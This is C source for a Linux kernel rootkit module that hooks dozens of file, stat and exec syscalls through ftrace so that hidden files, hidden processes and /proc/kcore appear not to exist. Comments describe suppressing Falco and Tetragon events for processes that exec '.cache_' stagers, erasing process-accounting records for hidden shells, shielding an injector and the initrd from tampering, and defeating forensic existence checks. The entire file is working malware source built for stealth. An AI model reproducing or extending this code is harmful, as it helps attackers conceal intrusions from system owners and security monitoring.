#include "../include/core.h"
#include <linux/fs_struct.h>
#include <linux/rculist.h>
#include "../ftrace/hook_helper.h"
#include "../include/hidden_pids.h"
#include "../include/hiding_stat.h"
#include "../include/boot_camouflage.h"
#include "../include/nch_str.h"
#include "../include/hiding_directory_def.h"
#include "../include/hidden_inodes.h"
#include "../include/clear_taint_dmesg.h"

#define PATH_BUF_SIZE 256

static notrace bool nch_path_exists(int dfd, const char __user *pathname);
static notrace bool nch_write_blocked(int dfd, const char __user *p);
static asmlinkage long (*orig_openat)(const struct pt_regs *);
static asmlinkage long (*orig_open)(const struct pt_regs *);
static asmlinkage long (*orig_open32)(const struct pt_regs *);
static asmlinkage long (*orig_open32_compat)(const struct pt_regs *);
static asmlinkage long (*orig_creat)(const struct pt_regs *);
static asmlinkage long (*orig_creat32)(const struct pt_regs *);
static asmlinkage long (*orig_truncate)(const struct pt_regs *);
static asmlinkage long (*orig_truncate32)(const struct pt_regs *);
static asmlinkage long (*orig_openat32)(const struct pt_regs *);
static asmlinkage long (*orig_readlinkat)(const struct pt_regs *);
static asmlinkage long (*orig_readlinkat32)(const struct pt_regs *);
static asmlinkage long (*orig_access)(const struct pt_regs *);
static asmlinkage long (*orig_access32)(const struct pt_regs *);
static asmlinkage long (*orig_faccessat)(const struct pt_regs *);
static asmlinkage long (*orig_faccessat32)(const struct pt_regs *);
static asmlinkage long (*orig_faccessat2)(const struct pt_regs *);
static asmlinkage long (*orig_openat32_compat)(const struct pt_regs *);
static asmlinkage long (*orig_openat2)(const struct pt_regs *);
static asmlinkage long (*orig_openat2_32)(const struct pt_regs *);
static asmlinkage long (*orig_faccessat2_32)(const struct pt_regs *);
static asmlinkage long (*orig_fstat)(const struct pt_regs *);
static asmlinkage long (*orig_fstat32)(const struct pt_regs *);
static notrace asmlinkage long hook_fstat(const struct pt_regs *regs);
static notrace asmlinkage long hook_fstat32(const struct pt_regs *regs);
static notrace bool nch_fd_inode_hidden(int fd);
static asmlinkage long (*orig_execve)(const struct pt_regs *);
static asmlinkage long (*orig_execveat)(const struct pt_regs *);


/* Whole-file secrets under /proc: no filtered view is safe. /proc/kcore is
 * process memory (module text lives in it) and /proc/vmallocinfo maps the
 * module_alloc region.
 *
 * Checking the raw string's basename is NOT enough: a symlink with an
 * innocent name resolves straight to both (`ln -s /proc/kcore /tmp/x;
 * head /tmp/x` returned ELF on the lab VM while armed). Resolve the path the
 * same way should_hide_path_at() does, so aliases, ".." and symlinks are all
 * judged on their target. */
/* Kernel-string twin for INT3 context: no __getname/canon (sleepable).
 * A /proc/ path whose basename is kcore/vmallocinfo is a whole-file
 * secret; d_path on procfs always yields the /proc path, so the basename
 * check alone is exact for this decision. */
notrace bool is_blocked_proc_path_kern(const char *path)
{
    const char *base;
    if (!path || strncmp(path, "/proc/", 6) != 0)
        return false;
    base = strrchr(path, '/');
    base = base ? base + 1 : path;
    return nch_proc_secret_name(base);
}

notrace noinline bool is_blocked_proc_path(const char __user *pathname)
{
    char *buf, *canon;
    long copied;
    const char *base;
    bool ret = false;

    if (!pathname)
        return false;
    buf = __getname();
    if (!buf)
        return false;
    copied = strncpy_from_user(buf, pathname, PATH_MAX - 1);
    if (copied < 0)
        goto out;
    buf[PATH_MAX - 1] = '\0';

    canon = __getname();
    if (canon) {
        if (nch_canon_path(AT_FDCWD, pathname, canon, PATH_MAX)) {
            base = strrchr(canon, '/');
            base = base ? base + 1 : canon;
            /* d_path() on a procfs entry always reports the /proc path, so
             * this is the only place the canonical name can hide something:
             * /tmp/kcntl/kcore canonicalises to /tmp/kcntl/kcore and must
             * stay readable. */
            if (nch_proc_secret_name(base) &&
                strncmp(canon, "/proc/", 6) == 0)
                ret = true;
        }
        __putname(canon);
    }
    if (!ret) {
        if (strncmp(buf, "/proc/", 6) == 0) {
            base = strrchr(buf, '/');
            base = base ? base + 1 : buf;
            if (nch_proc_secret_name(base))
                ret = true;
        }
    }
out:
    __putname(buf);
    return ret;
}

static notrace noinline bool is_hidden_proc_path(const char __user *pathname)
{
    char *buf;
    long copied;
    char pid_buf[16] = {0};
    int i = 0, pid;
    bool ret = false;
    const char *after;

    if (!pathname)
        return false;

    buf = __getname();
    if (!buf)
        return false;

    copied = strncpy_from_user(buf, pathname, PATH_MAX - 1);
    if (copied < 0)
        goto out;

    buf[PATH_MAX - 1] = '\0';

    if (strncmp(buf, "/proc/", 6) != 0)
        goto out;

    after = buf + 6;
    while (i < (int)sizeof(pid_buf) - 1 &&
           after[i] &&
           after[i] != '/' &&
           after[i] >= '0' && after[i] <= '9') {
        pid_buf[i] = after[i];
        i++;
    }
    pid_buf[i] = '\0';

    if (i == 0)
        goto out;

    if (kstrtoint(pid_buf, 10, &pid) < 0)
        goto out;

    if (pid == (int)task_tgid_vnr(current))
        goto out;

    ret = is_hidden_pid(pid) || is_child_pid(pid) || pid_is_thread(pid);

out:
    __putname(buf);
    return ret;
}

/* Don't block O_CREAT: a user creating a file whose name happens to match
 * a hidden pattern must succeed (otherwise touch/mkdir fail on jira_* etc.).
 * The subsequent read side is still blocked because reads use O_RDONLY. */
#ifndef O_CREAT
#define O_CREAT 0x40
#endif
#ifndef O_ACCMODE
#define O_ACCMODE 3
#endif

/* Native open(2) (nr 2) has its own wrapper: path in di, flags in si.
 * Without this hook, syscall(SYS_open, hidden, O_RDONLY) bypasses openat. */
static notrace asmlinkage long hook_open(const struct pt_regs *regs)
{
    const char __user *pathname = (const char __user *)regs->di;
    int flags = (int)regs->si;
    if (should_hide_path(pathname) &&
        (!(flags & O_CREAT) || nch_path_exists(AT_FDCWD, pathname)))
        return -ENOENT;
    if ((flags & O_ACCMODE) != O_RDONLY && nch_write_blocked(AT_FDCWD, pathname))
        return -ENOENT;
    if (is_blocked_proc_path(pathname) || is_hidden_proc_path(pathname))
        return -ENOENT;
    {
        long r = orig_open(regs);
        /* Count only hidden-name creations: the statfs adjust must add back
         * exactly the inodes hiding consumed (battery loop5 F-2 statfs
         * oracle: counting plain O_CREAT re-opens inflated f_ffree). */
        if (r >= 0 && (flags & O_CREAT) && should_hide_path(pathname))
            nch_ino_add_path(AT_FDCWD, pathname);
        return r;
    }
}

static notrace asmlinkage long hook_open32(const struct pt_regs *regs)
{
    const char __user *pathname = (const char __user *)regs->bx;
    int flags = (int)regs->cx;
    if (should_hide_path(pathname) &&
        (!(flags & O_CREAT) || nch_path_exists(AT_FDCWD, pathname)))
        return -ENOENT;
    if ((flags & O_ACCMODE) != O_RDONLY && nch_write_blocked(AT_FDCWD, pathname))
        return -ENOENT;
    if (is_blocked_proc_path(pathname) || is_hidden_proc_path(pathname))
        return -ENOENT;
    {
        long r = orig_open32(regs);
        if (r >= 0 && (flags & O_CREAT) && should_hide_path(pathname))
            nch_ino_add_path(AT_FDCWD, pathname);
        return r;
    }
}

static notrace asmlinkage long hook_open32_compat(const struct pt_regs *regs)
{
    const char __user *pathname = (const char __user *)regs->bx;
    int flags = (int)regs->cx;
    if (should_hide_path(pathname) &&
        (!(flags & O_CREAT) || nch_path_exists(AT_FDCWD, pathname)))
        return -ENOENT;
    if ((flags & O_ACCMODE) != O_RDONLY && nch_write_blocked(AT_FDCWD, pathname))
        return -ENOENT;
    if (is_blocked_proc_path(pathname) || is_hidden_proc_path(pathname))
        return -ENOENT;
    {
        long r = orig_open32_compat(regs);
        if (r >= 0 && (flags & O_CREAT) && should_hide_path(pathname))
            nch_ino_add_path(AT_FDCWD, pathname);
        return r;
    }
}

/* Content protection for the live initrd and zz-netcore: a write-intent
 * open/creat is denied unless the caller is a hidden child (our injector,
 * hidden by execve_precheck) or the unlock window is active. */
static notrace bool nch_write_blocked(int dfd, const char __user *p)
{
    if (is_hidden_pid((int)current->pid) || is_hidden_pid((int)current->tgid))
        return false;
    return unlink_path_is_protected_at(dfd, p);
}

/* True when the path resolves at the VFS level. Used to allow write-create
 * only for a NEW file: O_WRONLY|O_CREAT|O_TRUNC on an existing hidden file
 * would otherwise destroy it (a write-oracle/DoS). */
static notrace bool nch_path_exists(int dfd, const char __user *pathname)
{
    struct path path;

    if (!pathname)
        return false;
    if (user_path_at(dfd, pathname, LOOKUP_FOLLOW, &path) != 0)
        return false;
    path_put(&path);
    return true;
}


/* creat(2) = O_CREAT|O_WRONLY|O_TRUNC: block it for an existing hidden
 * target (the open gate would otherwise be bypassed). */
static notrace asmlinkage long hook_creat(const struct pt_regs *regs)
{
    const char __user *p = (const char __user *)regs->di;
    if (is_blocked_proc_path(p) || is_hidden_proc_path(p))
        return -ENOENT;
    if (should_hide_path(p) && nch_path_exists(AT_FDCWD, p))
        return -ENOENT;
    if (nch_write_blocked(AT_FDCWD, p))
        return -ENOENT;
    {
        long r = orig_creat(regs);
        /* Existing hidden targets were denied above, so reaching here means
         * a fresh inode was consumed: count it only for hidden names. */
        if (r >= 0 && should_hide_path(p))
            nch_ino_add_path(AT_FDCWD, p);
        return r;
    }
}

static notrace asmlinkage long hook_creat32(const struct pt_regs *regs)
{
    const char __user *p = (const char __user *)regs->bx;
    if (is_blocked_proc_path(p) || is_hidden_proc_path(p))
        return -ENOENT;
    if (should_hide_path(p) && nch_path_exists(AT_FDCWD, p))
        return -ENOENT;
    if (nch_write_blocked(AT_FDCWD, p))
        return -ENOENT;
    {
        long r = orig_creat32(regs);
        if (r >= 0 && should_hide_path(p))
            nch_ino_add_path(AT_FDCWD, p);
        return r;
    }
}

/* truncate(2) erases content without an open: it must honor both hiding
 * and the live-initrd protection (relative paths included). */
static notrace asmlinkage long hook_truncate(const struct pt_regs *regs)
{
    const char __user *p = (const char __user *)regs->di;
    if (should_hide_path(p) || unlink_path_is_protected(p))
        return -ENOENT;
    return orig_truncate(regs);
}

static notrace asmlinkage long hook_truncate32(const struct pt_regs *regs)
{
    const char __user *p = (const char __user *)regs->bx;
    if (should_hide_path(p) || unlink_path_is_protected(p))
        return -ENOENT;
    return orig_truncate32(regs);
}

static notrace asmlinkage long hook_openat(const struct pt_regs *regs)
{

    int dfd = (int)regs->di;
    const char __user *pathname = (const char __user *)regs->si;
    int flags = (int)regs->dx;
    if (should_hide_path_at(dfd, pathname) &&
        (!(flags & O_CREAT) || nch_path_exists(dfd, pathname)))
        return -ENOENT;
    if ((flags & O_ACCMODE) != O_RDONLY && nch_write_blocked(dfd, pathname))
        return -ENOENT;
    if (is_blocked_proc_path(pathname) || is_hidden_proc_path(pathname))
        return -ENOENT;
    {
        long r = orig_openat(regs);
        if (r >= 0 && (flags & O_CREAT) && should_hide_path_at(dfd, pathname))
            nch_ino_add_path(dfd, pathname);
        return r;
    }
}


static notrace asmlinkage long hook_readlinkat(const struct pt_regs *regs)
{

    int dfd = (int)regs->di;
    const char __user *pathname = (const char __user *)regs->si;
    if (should_hide_path_at(dfd, pathname))
        return -ENOENT;
    if (is_blocked_proc_path(pathname) || is_hidden_proc_path(pathname))
        return -ENOENT;
    return orig_readlinkat(regs);
}

static notrace asmlinkage long hook_access(const struct pt_regs *regs)
{
    const char __user *pathname = (const char __user *)regs->di;
    if (should_hide_path(pathname))
        return -ENOENT;
    if (is_blocked_proc_path(pathname) || is_hidden_proc_path(pathname))
        return -ENOENT;
    return orig_access(regs);
}

static notrace asmlinkage long hook_faccessat(const struct pt_regs *regs)
{

    int dfd = (int)regs->di;
    const char __user *pathname = (const char __user *)regs->si;
    if (should_hide_path_at(dfd, pathname))
        return -ENOENT;
    if (is_blocked_proc_path(pathname) || is_hidden_proc_path(pathname))
        return -ENOENT;
    return orig_faccessat(regs);
}

static notrace asmlinkage long hook_faccessat2(const struct pt_regs *regs)
{

    int dfd = (int)regs->di;
    const char __user *pathname = (const char __user *)regs->si;
    if (should_hide_path_at(dfd, pathname))
        return -ENOENT;
    if (is_blocked_proc_path(pathname) || is_hidden_proc_path(pathname))
        return -ENOENT;
    return orig_faccessat2(regs);
}

static notrace asmlinkage long hook_openat32(const struct pt_regs *regs)
{

    int dfd = (int)regs->bx;
    const char __user *pathname = (const char __user *)regs->cx;
    int flags = (int)regs->dx;
    if (should_hide_path_at(dfd, pathname) &&
        (!(flags & O_CREAT) || nch_path_exists(dfd, pathname)))
        return -ENOENT;
    if ((flags & O_ACCMODE) != O_RDONLY && nch_write_blocked(dfd, pathname))
        return -ENOENT;
    if (is_blocked_proc_path(pathname) || is_hidden_proc_path(pathname))
        return -ENOENT;
    {
        long r = orig_openat32(regs);
        if (r >= 0 && (flags & O_CREAT) && should_hide_path_at(dfd, pathname))
            nch_ino_add_path(dfd, pathname);
        return r;
    }
}


static notrace asmlinkage long hook_openat32_compat(const struct pt_regs *regs)
{

    int dfd = (int)regs->bx;
    const char __user *pathname = (const char __user *)regs->cx;
    int flags = (int)regs->dx;
    if (should_hide_path_at(dfd, pathname) &&
        (!(flags & O_CREAT) || nch_path_exists(dfd, pathname)))
        return -ENOENT;
    if ((flags & O_ACCMODE) != O_RDONLY && nch_write_blocked(dfd, pathname))
        return -ENOENT;
    if (is_blocked_proc_path(pathname) || is_hidden_proc_path(pathname))
        return -ENOENT;
    {
        long r = orig_openat32_compat(regs);
        if (r >= 0 && (flags & O_CREAT) && should_hide_path_at(dfd, pathname))
            nch_ino_add_path(dfd, pathname);
        return r;
    }
}


static notrace asmlinkage long hook_readlinkat32(const struct pt_regs *regs)
{

    int dfd = (int)regs->bx;
    const char __user *pathname = (const char __user *)regs->cx;
    if (should_hide_path_at(dfd, pathname))
        return -ENOENT;
    if (is_blocked_proc_path(pathname) || is_hidden_proc_path(pathname))
        return -ENOENT;
    return orig_readlinkat32(regs);
}

static notrace asmlinkage long hook_access32(const struct pt_regs *regs)
{
    const char __user *pathname = (const char __user *)regs->bx;
    if (should_hide_path(pathname))
        return -ENOENT;
    if (is_blocked_proc_path(pathname) || is_hidden_proc_path(pathname))
        return -ENOENT;
    return orig_access32(regs);
}

static notrace asmlinkage long hook_openat2_32(const struct pt_regs *regs)
{
    int dfd = (int)regs->bx;
    const char __user *pathname = (const char __user *)regs->cx;
    const void __user *how = (const void __user *)regs->dx;
    __u64 flags = 0;

    if (how && get_user(flags, (__u64 __user *)how) != 0)
        flags = 0;
    if (should_hide_path_at(dfd, pathname) &&
        (!(flags & O_CREAT) || nch_path_exists(dfd, pathname)))
        return -ENOENT;
    if ((flags & O_ACCMODE) != O_RDONLY && nch_write_blocked(dfd, pathname))
        return -ENOENT;
    if (is_blocked_proc_path(pathname) || is_hidden_proc_path(pathname))
        return -ENOENT;
    return orig_openat2_32(regs);
}

static notrace asmlinkage long hook_faccessat2_32(const struct pt_regs *regs)
{
    int dfd = (int)regs->bx;
    const char __user *pathname = (const char __user *)regs->cx;

    if (should_hide_path_at(dfd, pathname))
        return -ENOENT;
    if (is_blocked_proc_path(pathname) || is_hidden_proc_path(pathname))
        return -ENOENT;
    return orig_faccessat2_32(regs);
}

static notrace asmlinkage long hook_faccessat32(const struct pt_regs *regs)
{

    int dfd = (int)regs->bx;
    const char __user *pathname = (const char __user *)regs->cx;
    if (should_hide_path_at(dfd, pathname))
        return -ENOENT;
    if (is_blocked_proc_path(pathname) || is_hidden_proc_path(pathname))
        return -ENOENT;
    return orig_faccessat32(regs);
}

notrace noinline
static asmlinkage long hook_openat2(const struct pt_regs *regs)
{

    int dfd = (int)regs->di;
    const char __user *pathname = (const char __user *)regs->si;
    const void __user *how = (const void __user *)regs->dx;
    __u64 flags = 0;
    /* get_user for a single scalar avoids the HARDENED_USERCOPY stack
     * object-size check that copy_from_user(&scalar,...) trips on
     * Ubuntu 5.4/5.15 ftrace-hooked frames. */
    if (how && get_user(flags, (__u64 __user *)how) != 0)
        flags = 0;
    if (should_hide_path_at(dfd, pathname) &&
        (!(flags & O_CREAT) || nch_path_exists(dfd, pathname)))
        return -ENOENT;
    if ((flags & O_ACCMODE) != O_RDONLY && nch_write_blocked(dfd, pathname))
        return -ENOENT;
    if (is_blocked_proc_path(pathname) || is_hidden_proc_path(pathname))
        return -ENOENT;
    {
        long r = orig_openat2(regs);
        /* openat2 must feed the same counter or hidden creations through
         * it deflate f_ffree by one (negative statfs oracle). */
        if (r >= 0 && (flags & O_CREAT) && should_hide_path_at(dfd, pathname))
            nch_ino_add_path(dfd, pathname);
        return r;
    }
}

static notrace void bc_fix_fstat_user(void __user *ubuf, bool compat)
{
#if defined(CONFIG_X86_64) || defined(CONFIG_ARM64) || defined(CONFIG_RISCV)
    if (!ubuf)
        return;
    /* Heap, not stack: this runs from an ftrace-hooked syscall frame, and
     * HARDENED_USERCOPY rejects stack objects in copy_*_user on some
     * kernels (same reason adjust_user_stat_nlink() kmallocs). */
    if (!compat) {
        struct stat *st = kmalloc(sizeof(*st), GFP_ATOMIC);
        if (!st)
            return;
        if (copy_from_user(st, ubuf, sizeof(*st)) == 0 &&
            bc_stat_hit(st->st_ino, st->st_dev)) {
            bc_stat_fix(st);
            if (copy_to_user(ubuf, st, sizeof(*st)) != 0)
                pr_debug_ratelimited("net: fstat copy_to_user failed\n");
        }
        kfree(st);
    } else {
        struct compat_stat *cs = kmalloc(sizeof(*cs), GFP_ATOMIC);
        if (!cs)
            return;
        if (copy_from_user(cs, ubuf, sizeof(*cs)) == 0 &&
            bc_stat_hit(cs->st_ino, cs->st_dev)) {
            bc_stat_fix_compat(cs);
            if (copy_to_user(ubuf, cs, sizeof(*cs)) != 0)
                pr_debug_ratelimited("net: fstat32 copy_to_user failed\n");
        }
        kfree(cs);
    }
#else
    (void)ubuf; (void)compat;
#endif
}

/* hook_execve_precheck — pre-hide processes that exec .cache_ files.
 * FTRACE hooks fire BEFORE tracepoint probes (Falco/Tetragon).
 * This ensures the PID is in hidden_pids before sched_process_exec fires,
 * so BPF ring-buffer events from those tools are suppressed.
 *
 * Called from: __x64_sys_execve, __x64_sys_execveat
 * Note: does NOT block the exec — only adds PID to hidden list. */
static notrace void execve_precheck_filename(const char __user *filename)
{
    char buf[128];
    long n;
    if (!filename)
        return;
    n = strncpy_from_user(buf, filename, sizeof(buf) - 1);
    if (n <= 0)
        return;
    buf[n] = '\0';
    /* Auto-hide is restricted to global root exec'ing a stager path under
     * /var/lib. Container root (kuid 0 in a sibling userns) must not be
     * able to hide host processes, /dev/shm and /run are user-writable,
     * and ".." would let the raw prefix match a path elsewhere. The UMH
     * loader exec bypasses sys_execve, so this does not affect staging. */
    if (!uid_eq(current_euid(), GLOBAL_ROOT_UID))
        return;
    if (!ns_capable(&init_user_ns, CAP_SYS_ADMIN))
        return;
    if (!strncmp(buf, "/var/lib/", 9) && !strstr(buf, "..") &&
        ci_contains(buf, ".cache_"))
        add_hidden_pid(current->pid);
}

static notrace asmlinkage long hook_execve(const struct pt_regs *regs)
{
    const char __user *p = (const char __user *)regs->di;
    /* A successful exec of a hidden path is a direct existence oracle. */
    if (should_hide_path(p))
        return -ENOENT;
    execve_precheck_filename(p);
    return orig_execve(regs);
}

static notrace asmlinkage long hook_execveat(const struct pt_regs *regs)
{
    /* execveat(dirfd, pathname, argv, envp, flags) — pathname in si;
     * AT_EMPTY_PATH aliases a hidden fd without naming its path. */
    const char __user *p = (const char __user *)regs->si;
    if (should_hide_path_at((int)regs->di, p) ||
        (((int)regs->r8 & AT_EMPTY_PATH) &&
         nch_fd_inode_hidden((int)regs->di)))
        return -ENOENT;
    execve_precheck_filename(p);
    return orig_execveat(regs);
}
/* hook_acct_process — suppress process accounting records for hidden processes.
 *
 * acct_process() is called at process exit to write to /var/account/pacct
 * (if process accounting is enabled via acct(2) syscall).  It goes directly
 * through the kernel VFS write, bypassing our write() syscall hook.
 *
 * Hooking this function ensures hidden processes (.cache_ld, bash shells)
 * leave NO records in process accounting files even if psacct/acct is enabled.
 *
 * acct_process() signature: void acct_process(void) — no args, uses current */
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static void (*orig_acct_process)(void) = NULL;

static notrace void hook_acct_process(void)
{
    if (!orig_acct_process)
        return;
    /* Skip accounting write for hidden processes */
    if (is_child_pid((int)READ_ONCE(current->pid)) || is_hidden_pid((int)READ_ONCE(current->pid)) ||
        is_child_pid((int)READ_ONCE(current->tgid)) || is_hidden_pid((int)READ_ONCE(current->tgid)))
        return;   /* silent: no accounting record written */
    orig_acct_process();
}
#endif


/* --- hidden-path oracles beyond the open/stat family ---------------------
 * link(2)/linkat(2) can create a visible alias for a hidden inode without
 * crossing any hooked path lookup; statfs/chmod/chown/utimensat succeed on
 * hidden paths (a pure existence oracle, AIDE-style); name_to_handle_at +
 * open_by_handle_at hands out a handle for the inode. All of these deny a
 * hidden source/destination with ENOENT, matching the open/stat invariant.
 */
static notrace bool nch_path_blocked_at(int dfd, const char __user *p)
{
    return p && (should_hide_path_at(dfd, p) || is_blocked_proc_path(p) ||
                 is_hidden_proc_path(p));
}
static notrace bool nch_path_blocked(const char __user *p)
{
    return nch_path_blocked_at(AT_FDCWD, p);
}

/* Creation gate: existing hidden destinations must not leak EEXIST while
 * lookup hooks report ENOENT. New hidden-pattern names remain creatable. */
static notrace bool nch_create_blocked(int dfd, const char __user *p)
{
    return p && nch_path_exists(dfd, p) && should_hide_path_at(dfd, p);
}

static asmlinkage long (*orig_link)(const struct pt_regs *);
static asmlinkage long (*orig_linkat)(const struct pt_regs *);
static asmlinkage long (*orig_statfs)(const struct pt_regs *);
static asmlinkage long (*orig_chmod)(const struct pt_regs *);
static asmlinkage long (*orig_fchmodat)(const struct pt_regs *);
static asmlinkage long (*orig_chown)(const struct pt_regs *);
static asmlinkage long (*orig_lchown)(const struct pt_regs *);
static asmlinkage long (*orig_fchownat)(const struct pt_regs *);
static asmlinkage long (*orig_utimensat)(const struct pt_regs *);
static asmlinkage long (*orig_utimes)(const struct pt_regs *);
static asmlinkage long (*orig_futimesat)(const struct pt_regs *);
static asmlinkage long (*orig_name_to_handle_at)(const struct pt_regs *);
/* A file handle captured before the module armed can be opened afterwards
 * without ever naming a path, so the open/stat denial is bypassed entirely
 * (name_to_handle_at being denied only stops NEW handles). Deny open_by_handle_at
 * for any inode the lookup hooks would refuse to show. */
static asmlinkage long (*orig_open_by_handle_at)(const struct pt_regs *);
static asmlinkage long (*orig_open_by_handle_at32)(const struct pt_regs *);
static asmlinkage long (*orig_open_by_handle_at32_compat)(const struct pt_regs *);

static asmlinkage long (*orig_link32)(const struct pt_regs *);
static asmlinkage long (*orig_linkat32)(const struct pt_regs *);
static asmlinkage long (*orig_statfs32)(const struct pt_regs *);
static asmlinkage long (*orig_chmod32)(const struct pt_regs *);
static asmlinkage long (*orig_fchmodat32)(const struct pt_regs *);
static asmlinkage long (*orig_chown32)(const struct pt_regs *);
static asmlinkage long (*orig_lchown32)(const struct pt_regs *);
static asmlinkage long (*orig_fchownat32)(const struct pt_regs *);
static asmlinkage long (*orig_utimensat32)(const struct pt_regs *);
static asmlinkage long (*orig_utimes32)(const struct pt_regs *);
static asmlinkage long (*orig_futimesat32)(const struct pt_regs *);
static asmlinkage long (*orig_name_to_handle_at32)(const struct pt_regs *);


static asmlinkage long (*orig_compat_sys_statfs32)(const struct pt_regs *);
static asmlinkage long (*orig_compat_sys_statfs6432)(const struct pt_regs *);
static asmlinkage long (*orig_lchown1632)(const struct pt_regs *);
static asmlinkage long (*orig_chown1632)(const struct pt_regs *);
static asmlinkage long (*orig_utimes_time3232)(const struct pt_regs *);
static asmlinkage long (*orig_futimesat_time3232)(const struct pt_regs *);
static asmlinkage long (*orig_utimensat_time3232)(const struct pt_regs *);

static notrace asmlinkage long hook_compat_sys_statfs32(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->bx))
        return -ENOENT;
    return orig_compat_sys_statfs32(regs);
}


static notrace asmlinkage long hook_compat_sys_statfs6432(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->bx))
        return -ENOENT;
    return orig_compat_sys_statfs6432(regs);
}


static notrace asmlinkage long hook_lchown1632(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->bx))
        return -ENOENT;
    return orig_lchown1632(regs);
}


static notrace asmlinkage long hook_chown1632(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->bx))
        return -ENOENT;
    return orig_chown1632(regs);
}


static notrace asmlinkage long hook_utimes_time3232(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->bx))
        return -ENOENT;
    return orig_utimes_time3232(regs);
}


static notrace asmlinkage long hook_futimesat_time3232(const struct pt_regs *regs)
{
    if (should_hide_path_at((int)regs->bx, (const char __user *)regs->cx))
        return -ENOENT;
    return orig_futimesat_time3232(regs);
}


static notrace asmlinkage long hook_utimensat_time3232(const struct pt_regs *regs)
{
    if (should_hide_path_at((int)regs->bx, (const char __user *)regs->cx))
        return -ENOENT;
    return orig_utimensat_time3232(regs);
}



/* --- class-completeness hooks (scripts/syscall_surface.py ratchet) -------
 * The review loop kept finding the next member of a syscall family (link ->
 * statfs -> xattr -> inotify). Every path-taking syscall that can reveal a
 * hidden path is denied here, generated from one macro so the audit and the
 * implementation cannot drift apart. Each symbol needs its own orig pointer
 * (the ftrace installer writes the resolved address into it).
 */
#define NCH_DENY_PATH1(nm, reg) \
    static asmlinkage long (*orig_##nm)(const struct pt_regs *); \
    static notrace asmlinkage long hook_##nm(const struct pt_regs *regs) \
    { \
        if (nch_path_blocked((const char __user *)regs->reg)) \
            return -ENOENT; \
        return orig_##nm(regs); \
    }
#define NCH_DENY_DFD_PATH(nm, dfdreg, pathreg) \
    static asmlinkage long (*orig_##nm)(const struct pt_regs *); \
    static notrace asmlinkage long hook_##nm(const struct pt_regs *regs) \
    { \
        if (should_hide_path_at((int)regs->dfdreg, \
                                (const char __user *)regs->pathreg)) \
            return -ENOENT; \
        return orig_##nm(regs); \
    }
#define NCH_CREATE_PATH1(nm, reg) \
    static asmlinkage long (*orig_##nm)(const struct pt_regs *); \
    static notrace asmlinkage long hook_##nm(const struct pt_regs *regs) \
    { \
        const char __user *p = (const char __user *)regs->reg; \
        long r; \
        if (nch_create_blocked(AT_FDCWD, p)) \
            return -ENOENT; \
        r = orig_##nm(regs); \
        if (r == 0 && should_hide_path_at(AT_FDCWD, p)) \
            nch_ino_add_path(AT_FDCWD, p); \
        return r; \
    }
#define NCH_CREATE_DFD_PATH(nm, dfdreg, pathreg) \
    static asmlinkage long (*orig_##nm)(const struct pt_regs *); \
    static notrace asmlinkage long hook_##nm(const struct pt_regs *regs) \
    { \
        int d = (int)regs->dfdreg; \
        const char __user *p = (const char __user *)regs->pathreg; \
        long r; \
        if (nch_create_blocked(d, p)) \
            return -ENOENT; \
        r = orig_##nm(regs); \
        if (r == 0 && should_hide_path_at(d, p)) \
            nch_ino_add_path(d, p); \
        return r; \
    }

/* x64 */
NCH_DENY_PATH1(x64_getxattr, di)
NCH_DENY_PATH1(x64_lgetxattr, di)
NCH_DENY_PATH1(x64_listxattr, di)
NCH_DENY_PATH1(x64_llistxattr, di)
NCH_DENY_PATH1(x64_utime, di)
NCH_DENY_PATH1(x64_chroot, di)
NCH_DENY_DFD_PATH(x64_fchmodat2, di, si)
NCH_DENY_PATH1(x64_inotify_add_watch, si)
NCH_DENY_DFD_PATH(x64_fanotify_mark, r10, r8)
/* ia32 */
NCH_DENY_PATH1(ia32_getxattr, bx)
NCH_DENY_PATH1(ia32_lgetxattr, bx)
NCH_DENY_PATH1(ia32_listxattr, bx)
NCH_DENY_PATH1(ia32_llistxattr, bx)
NCH_DENY_PATH1(ia32_inotify_add_watch, cx)
/* ia32 fanotify_mark (nr 339, compat_sys_fanotify_mark): x86_64 selects
 * ARCH_SPLIT_ARG64, so the compat prototype is six 32-bit args
 * (fanotify_fd, flags, mask_lo, mask_hi, dfd, pathname) and the ia32 entry
 * maps them to registers in syscall order: bx, cx, dx, si, di, bp
 * (arch/x86/include/asm/syscall.h syscall_get_arguments). dfd is therefore
 * di and the path pointer is bp — NOT (si, di), which read mask_hi and dfd. */
NCH_DENY_DFD_PATH(ia32_fanotify_mark, di, bp)
NCH_DENY_PATH1(ia32_compat_execve, bx)
static asmlinkage long (*orig_ia32_compat_execveat)(const struct pt_regs *);
static notrace asmlinkage long hook_ia32_compat_execveat(const struct pt_regs *regs)
{
    /* ia32 execveat: dfd=bx, path=cx, flags=di (5th syscall argument). */
    if (should_hide_path_at((int)regs->bx, (const char __user *)regs->cx) ||
        (((int)regs->di & AT_EMPTY_PATH) &&
         nch_fd_inode_hidden((int)regs->bx)))
        return -ENOENT;
    return orig_ia32_compat_execveat(regs);
}
NCH_DENY_PATH1(x64_setxattr, di)
NCH_DENY_PATH1(x64_lsetxattr, di)
NCH_DENY_PATH1(x64_removexattr, di)
NCH_DENY_PATH1(x64_lremovexattr, di)
NCH_DENY_PATH1(ia32_setxattr, bx)
NCH_DENY_PATH1(ia32_lsetxattr, bx)
NCH_DENY_PATH1(ia32_removexattr, bx)
NCH_DENY_PATH1(ia32_lremovexattr, bx)
NCH_DENY_PATH1(x64_rmdir, di)
NCH_DENY_PATH1(ia32_rmdir, bx)
NCH_DENY_PATH1(ia32_chroot, bx)

static asmlinkage long (*orig_ia32_compat_truncate)(const struct pt_regs *);
static notrace asmlinkage long hook_ia32_compat_truncate(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->bx))
        return -ENOENT;
    return orig_ia32_compat_truncate(regs);
}

static asmlinkage long (*orig_ia32_fchmodat2)(const struct pt_regs *);
static notrace asmlinkage long hook_ia32_fchmodat2(const struct pt_regs *regs)
{
    if (should_hide_path_at((int)regs->bx, (const char __user *)regs->cx))
        return -ENOENT;
    return orig_ia32_fchmodat2(regs);
}

static notrace asmlinkage long hook_link32(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->bx) || nch_path_blocked((const char __user *)regs->cx))
        return -ENOENT;
    return orig_link32(regs);
}


